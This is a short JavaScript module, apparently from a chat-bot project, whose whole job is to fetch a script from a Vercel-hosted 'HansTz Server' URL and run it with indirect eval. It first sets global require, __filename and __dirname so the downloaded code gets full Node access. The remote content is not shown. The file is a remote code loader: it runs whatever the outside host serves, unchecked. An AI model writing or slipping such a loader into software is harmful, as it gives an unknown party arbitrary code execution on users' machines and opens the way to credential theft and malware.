import axios from 'axios';
import { createRequire } from 'module';
import { fileURLToPath } from 'url';
import { dirname } from 'path';

// Give the downloaded script the CommonJS variables it may expect
globalThis.require = createRequire(import.meta.url);
globalThis.__filename = fileURLToPath(import.meta.url);
globalThis.__dirname = dirname(globalThis.__filename);

const hans = "https://need-vortex-xmd-script-me-255753668.vercel.app/api/🇹🇿";

try {
    const { data } = await axios.get(hans, { timeout: 30000, responseType: 'text' });
    console.log("\x1b[32m✅ Successfully loaded script From HansTz Server.\x1b[0m");
    (0, eval)(data);
} catch (err) {
    console.error("\x1b[31m❌ Failed to load or run script from HansTz Server:\x1b[0m", err.stack || err.message);
}
